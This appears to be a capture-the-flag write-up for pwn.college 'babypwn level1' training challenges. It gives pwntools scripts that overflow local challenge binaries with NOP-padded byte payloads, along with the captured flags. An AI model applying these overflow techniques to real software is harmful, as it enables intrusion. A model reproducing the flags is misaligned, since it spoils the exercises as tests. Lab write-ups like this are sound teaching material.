## Solution
<details>
  <summary><b>teaching1</b></summary>

```python
from pwn import *

p = process("/babypwn_level1_teaching1")

print(p.recvuntil("Payload size? ").decode())
p.sendline("63")

print(p.recvuntil("written to it:\n\n").decode())
payload = b"\x90" * 40

for i in range(8):
    recv = p.recvline().decode()
    print(recv, end="")
    
    recv = recv.split(" ")
    padding = int(recv[1])
    value = p8(int(recv[12][:4], 16))
    payload += b"\x90" * padding + value

p.sendline(payload)
print(p.recvall().decode())
```
```bash
python3 babypwn.py
# pwn_college{a237ca77a78145a6097b2aa1a417c21f3658827e}
```
</details>

<details>
  <summary><b>testing1</b></summary>

```python
from pwn import *

p = process("/babypwn_level1_testing1")

print(p.recvuntil("Payload size? ").decode())
p.sendline("59")

payload = b"\x90" * 36 + b"\xb3" + \
          b"\x90" * 4 + b"\x48" + \
          b"\x90" * 2 + b"\xc3" + \
          b"\x90" * 4 + b"\xe9" + \
          b"\x90" * 3 + b"\xab" + \
          b"\x90" * 0 + b"\x30" + \
          b"\x90" * 1 + b"\x93" + \
          b"\x90" * 1 + b"\x23"

p.sendline(payload)
print(p.recvall().decode())
```
```bash
python3 babypwn.py
# pwn_college{c3b7e0e9ee9d2949cfe4679cf78cf9347d862334}
```
</details>

<details>
  <summary><b>testing2</b></summary>

```python
from pwn import *

p = process("/babypwn_level1_testing2")

print(p.recvuntil("Payload size? ").decode())
p.sendline("86")

payload = b"\x90" * 64 + b"\x28" + \
          b"\x90" * 3 + b"\x23" + \
          b"\x90" * 2 + b"\xb6" + \
          b"\x90" * 1 + b"\xa8" + \
          b"\x90" * 1 + b"\x20" + \
          b"\x90" * 3 + b"\x94" + \
          b"\x90" * 0 + b"\x5c" + \
          b"\x90" * 4 + b"\xd4"

p.sendline(payload)
print(p.recvall().decode())
```
```bash
python3 babypwn.py
# pwn_college{b44ea2b77410aeb491fab09f21290b179d56c810}
```
</details>